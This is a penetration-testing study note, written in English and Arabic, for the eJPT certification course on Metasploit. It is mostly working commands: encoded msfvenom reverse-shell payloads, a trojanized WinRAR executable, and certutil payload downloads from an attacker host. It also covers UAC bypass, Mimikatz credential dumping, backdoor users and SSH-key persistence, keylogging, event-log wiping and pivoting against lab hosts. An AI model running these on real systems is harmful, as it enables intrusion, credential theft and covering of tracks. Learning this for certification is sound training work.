# eJPT - Course 7: The Metasploit Framework (MSF)

#eJPT #metasploit #msfvenom #post-exploitation #persistence #pivoting #pentest

---

## 📌 Overview

```
Course 7 Topics:
├── Installing & Configuring MSF
├── MSFconsole Fundamentals
├── Workspaces
├── Nmap Integration
├── Msfvenom (Payloads & Encoding)
├── Resource Scripts
├── Exploitation (Windows & Linux)
├── Post Exploitation
│   ├── Meterpreter Fundamentals
│   ├── Windows Post Exploitation
│   ├── Linux Post Exploitation
├── Privilege Escalation
├── Persistence
├── Pivoting
└── Clearing Tracks
```

---

## ⚙️ Installing & Configuring MSF

```bash
# تشغيل PostgreSQL
sudo systemctl start postgresql
# أو
sudo service start postgresql

# إعداد قاعدة البيانات
msfdb init

# فتح MSF
msfconsole

# التحقق من الاتصال
db_status
```

---

## 🖥️ MSFconsole Fundamentals

```bash
back                                        # الرجوع من module
search -h                                   # help menu للـ search
search cve:2017 type:exploit platform:linux # بحث متقدم
sessions                                    # عرض الـ sessions
connect <IP> <Port>                         # اتصال مثل netcat
```

---

## 🗂️ Workspaces

```bash
db_status           # تحقق من الاتصال
workspace           # عرض كل الـ workspaces
workspace -h        # help menu
workspace -a test   # إنشاء workspace جديد
workspace test      # التبديل لـ workspace
workspace -d test   # حذف workspace
```

---

## 🔍 Nmap Integration

```bash
# حفظ نتيجة Nmap كـ XML
nmap -Pn -sS -sC -p445 demo.ine.local -oX nmap_result.xml

# استيراد ملف XML في MSF
db_import /path/to/nmap_result.xml

# عرض البيانات بعد الاستيراد
hosts
services

# تشغيل nmap مباشرة من MSF
db_nmap -Pn -sS -sC -p445 demo.ine.local
```

> [!important] ملف الـ nmap لازم يكون بصيغة **XML** عشان تقدر تستورده في MSF

---

## 💣 Msfvenom - Generating Payloads

```bash
# عرض كل الـ payloads
msfvenom --list payloads

# عرض كل الـ formats
msfvenom --list formats

# عرض كل الـ encoders
msfvenom --list encoders
```

### Windows Payloads

```bash
# x86 Windows Payload
msfvenom -a x86 -p windows/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=1234 -f exe > payload86.exe

# Encoded Payload (1 iteration - default)
msfvenom -p windows/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=4444 -e x86/shikata_ga_nai -f exe > payload.exe

# Encoded Payload (10 iterations - أقوى)
msfvenom -p windows/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=4444 -i 10 -e x86/shikata_ga_nai -f exe > payload.exe

# Inject في Executable موجود (WinRAR)
msfvenom -p windows/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=1234 -e x86/shikata_ga_nai -i 10 \
-f exe -x /Downloads/winrar.exe > wrar.exe

# نفسه + الحفاظ على وظيفة البرنامج الأصلي
msfvenom -p windows/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=1234 -e x86/shikata_ga_nai -i 10 \
-f exe -k -x /Downloads/winrar.exe > wrar.exe
```

### Linux Payloads

```bash
# x86 Linux Payload
msfvenom -p linux/x86/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=5555 -f elf > payload

# x64 Encoded Linux Payload
msfvenom -p linux/x64/meterpreter/reverse_tcp \
LHOST=10.10.10.5 LPORT=4444 -i 10 -e x86/shikata_ga_nai -f elf > payload
```

| Flag | المعنى |
|------|--------|
| `-a` | architecture (x86/x64) |
| `-p` | الـ payload |
| `-f` | format الملف (exe/elf/etc) |
| `-e` | الـ encoder |
| `-i` | عدد iterations التشفير |
| `-x` | template executable |
| `-k` | الحفاظ على وظيفة الـ template |

### نقل الـ Payload للـ Target
```bash
# على Kali
sudo python -m SimpleHTTPServer 80

# على الـ target (Windows cmd)
certutil -urlcache -f http://<KALI_IP>/payload.exe payload.exe
```

---

## 📜 Resource Scripts (Automation)

```bash
# مسار الـ scripts الجاهزة
ls -la /usr/share/metasploit-framework/scripts/resource
```

### إنشاء RC Script
```bash
nano handler.rc
```
```
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST eth0
set LPORT 4444
run
```

```bash
# تشغيل الـ script
msfconsole -r handler.rc

# أو تحميله من داخل msfconsole
resource /Desktop/handler.rc
```

### إنشاء RC Script تلقائياً من داخل MSF
```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.24.24
run
makerc /path/to/portscan.rc    # حفظ كل الأوامر السابقة كـ script
```

---

## 💥 Exploitation

### Windows - Apache Tomcat (Port 8080)

```bash
db_nmap -sS -sC -sV -p- -O -T4 demo.ine.local
search type:exploit name:tomcat_jsp
# بعد اختيار الـ module
set payload java/jsp_shell_bind_tcp
set SHELL cmd
run

# ترقية الـ shell لـ Meterpreter
# CTRL+Z لـ background
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f exe > meterpreter.exe
# هوست الملف
sudo python -m SimpleHTTPServer 80
# على الـ target
certutil -urlcache -f http://10.10.10.5/meterpreter.exe meterpreter.exe
# شغّل listener
msfconsole -r handler.rc
```

### Linux - vsftpd (FTP)

```bash
search vsftpd
# exploit → CTRL+Z → ترقية الـ shell
search shell_to_meterpreter
# أو
sessions -u 1    # ترقية تلقائية
```

### Linux - Samba

```bash
search type:exploit name:samba
use exploit/linux/samba/is_known_pipename
check    # تحقق من الـ vulnerability قبل الاستغلال
```

### Linux - SMTP Haraka

```bash
search type:exploit name:haraka
use exploit/linux/smtp/haraka
set SVRPORT 9898
set email_to root@attackdefense.test
set payload linux/x64/meterpreter_reverse_http
run
```

---

## 🔧 Meterpreter Fundamentals

```bash
sysinfo                          # معلومات الـ kernel والـ OS
getuid                           # الـ user الحالي
getprivs                         # الصلاحيات
background                       # background الـ session
ps                               # عرض الـ processes
migrate <PID>                    # migrate لـ process
migrate -N apache2               # migrate بالاسم
pgrep explorer                   # البحث عن PID بالاسم
shell                            # فتح native shell
execute -f ifconfig              # تنفيذ command بدون shell
download flag.zip                # تحميل ملف
search -d /usr/bin -f *backdoor* # بحث في directory معين
search -f *.txt                  # بحث بامتداد
sessions -u 1                    # ترقية session لـ meterpreter
sessions -n victim-1 -i 1        # تسمية session
sessions -K                      # إغلاق كل الـ sessions
```

### بعد فتح الـ Shell
```bash
/bin/bash -i
export TERM=xterm
# CTRL+C للرجوع لـ meterpreter
```

---

## ⬆️ Windows Post Exploitation

### الأوامر الأساسية
```bash
getsystem        # محاولة رفع الصلاحيات تلقائياً
getuid           # التحقق من الصلاحيات
hashdump         # dump الـ hashes
show_mount       # معلومات الـ Disk
ps               # قائمة الـ processes
```

### أهم الـ Post Exploitation Modules

| Module | الاستخدام |
|--------|-----------|
| `post/windows/manage/archmigrate` | ترحيل x86 → x64 |
| `post/windows/gather/win_privs` | عرض الصلاحيات |
| `post/windows/gather/enum_logged_on` | المستخدمين المتصلين |
| `post/windows/gather/checkvm` | هل الـ target VM؟ |
| `post/windows/gather/enum_applications` | البرامج المثبتة |
| `post/windows/gather/enum_av_excluded` | الـ Antivirus |
| `post/windows/gather/enum_computers` | أجهزة الـ network |
| `post/windows/gather/enum_patches` | الـ patches المثبتة |
| `post/windows/gather/enum_shares` | الـ Shares |
| `post/windows/manage/enable_rdp` | تفعيل RDP |

> [!tip] كل البيانات بتتحفظ في `/root/.msf4/loot/` — استخدم `loot` لعرضها

---

## ⬆️ Windows Privilege Escalation

### Bypass UAC
```bash
getsystem        # جرب الأول
getprivs
shell
net users
net localgroup administrators

# لو admin في الـ administrators group
search bypassuac
use exploit/windows/local/bypassuac_injection
# set payload + LPORT + TARGET
run
# في الـ session الجديدة
getsystem        # هينجح دلوقتي
```

### Token Impersonation
```bash
pgrep explorer
migrate <PID>
getprivs                              # دور على SeImpersonatePrivilege
load incognito
list_tokens -u
impersonate_token "DOMAIN\Administrator"
getuid
migrate <PID>
getprivs
```

---

## 🔑 Mimikatz / Kiwi (Windows)

```bash
# في meterpreter (بعد migrate لـ lsass)
load kiwi
lsa_dump_sam
lsa_dump_secrets

# أو upload mimikatz.exe
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
# داخل mimikatz
privilege::debug        # لازم = 20 OK
lsadump::sam
lsadump::secrets
sekurlsa::logonpasswords
```

---

## 🔐 Persistence

### Windows Persistence
```bash
search type:post platform:windows name:persistence
use exploit/linux/local/persistence_service
# set payload windows/meterpreter/reverse_tcp
run

# اختبار الـ persistence
sessions -K
use multi/handler
# set نفس الـ LPORT والـ payload
run    # هيتصل تلقائياً
```

### تفعيل RDP والاتصال
```bash
use post/windows/manage/enable_rdp
# بعد التفعيل
shell
net users
net user administrator hacker123321
# الاتصال
xfreerdp /u:administrator /p:hacker123321 /v:demo.ine.local
```

### Linux Persistence (SSH Key)
```bash
# إنشاء backdoor user
useradd -m ftp -s /bin/bash
passwd ftp
usermod -aG root ftp         # إضافة لـ root group

# أو بـ MSF module
search platform:linux name:persistence
use exploit/linux/local/sshkey_persistence
run
loot    # للحصول على الـ id_rsa key

# الاتصال بالـ key
nano id_rsa    # الصق الـ key
chmod 0400 id_rsa
ssh -i id_rsa root@demo.ine.local
```

---

## 🕹️ Keylogging (Windows)

```bash
getuid
getprivs
pgrep explorer
migrate <PID>

keyscan_start       # بدء تسجيل الضغطات
# (المستخدم يكتب على الجهاز)
keyscan_dump        # عرض المسجّل
keyscan_stop        # إيقاف التسجيل
```

---

## 🧹 Clearing Windows Event Logs

```bash
# أنواع الـ logs
# Application Logs / System Logs / Security Logs

# مسح كل الـ logs دفعة واحدة
clearev
```

> [!warning] محتاج **elevated privileges** لمسح الـ logs

---

## 🔀 Pivoting

### السيناريو
```
Kali ←→ Victim1 (10.2.27.1) ←→ Victim2 (10.2.27.187)
         ↑ نقدر نوصله          ↑ مش نقدر نوصله مباشرة
```

### الخطوات

```bash
# 1. بعد اختراق Victim1
run autoroute -s 10.2.27.0/20

# 2. تسمية الـ session
sessions -n victim-1 -i 1

# 3. background الـ session
background

# 4. Portscan على Victim2 عبر الـ route (MSF modules فقط)
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.2.27.187
run
```

### Port Forwarding (لاستخدام أدوات خارجية)
```bash
# إعداد port forwarding
portfwd add -l 1234 -p 80 -r <Victim2_IP>

# الـ scan عبر الـ forwarded port
db_nmap -sS -sV -p1234 localhost
```

| Flag | المعنى |
|------|--------|
| `-l` | الـ local port على Kali |
| `-p` | الـ port على Victim2 |
| `-r` | الـ IP بتاع Victim2 |

> [!important] لو لقيت exploit لـ Victim2، استخدم **`bind_tcp`** مش `reverse_tcp`

---

## 🐧 Linux Post Exploitation

### Native Commands
```bash
whoami
cat /etc/passwd
groups root
uname -r          # kernel version
ps aux            # كل الـ processes
netstat -antp     # الـ open ports
env               # environment variables
```

### أهم الـ Post Exploitation Modules

| Module | الاستخدام |
|--------|-----------|
| `post/linux/gather/enum_configs` | إعدادات الـ system |
| `post/multi/gather/env` | الـ environment |
| `post/linux/gather/enum_network` | إعدادات الـ network |
| `post/linux/gather/enum_protections` | الـ security protections |
| `post/linux/gather/enum_system` | معلومات الـ system |
| `post/linux/gather/checkcontainer` | هل في Docker؟ |
| `post/linux/gather/checkvm` | هل VM؟ |
| `post/linux/gather/enum_users_history` | history المستخدمين |
| `post/multi/gather/ssh_creds` | SSH credentials |
| `post/multi/gather/docker_creds` | Docker credentials |
| `post/linux/gather/enum_psk` | PSK keys |
| `post/linux/gather/phpmyadmin_credsteal` | phpMyAdmin creds |

### Linux Privilege Escalation
```bash
ps aux    # دور على processes قديمة
search chkrootkit
use exploit/unix/local/chkrootkit    # مثال: chkrootkit 0.49
```

### Dumping Linux Hashes
```bash
search hashdump
use post/linux/gather/hashdump
# بعد run
loot    # للحصول على مسار الـ hashes file

# Crack بـ John the Ripper
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

### إنشاء Users
```bash
passwd root                      # تغيير password الـ root
useradd -m alex -s /bin/bash     # إنشاء user جديد
passwd alex                      # تعيين password
```

---

## 🗂️ Quick Reference - الـ Flow الكامل

```
1. nmap / db_nmap          → اكتشاف الـ services
2. search + use module     → اختيار الـ exploit
3. set options + run       → الاستغلال
4. sessions -u 1           → ترقية لـ Meterpreter
5. sysinfo / getuid        → enumeration أولي
6. getsystem / bypassuac   → رفع الصلاحيات
7. hashdump / kiwi         → سرقة الـ credentials
8. persistence module      → ثبات على الـ target
9. clearev                 → مسح الآثار
```

---

## 🔗 Related Notes

- [[eJPT - Course 5 - Windows Attacks]]
- [[eJPT - Course 5 - Linux Attacks]]
- [[eJPT - Course 6 - Network-Based Attacks]]
- [[Msfvenom Cheatsheet]]
- [[Mimikatz Cheatsheet]]
- [[Pivoting & Tunneling]]

---

*Last Updated: 2025 | Source: eJPT Course 7 Notes*
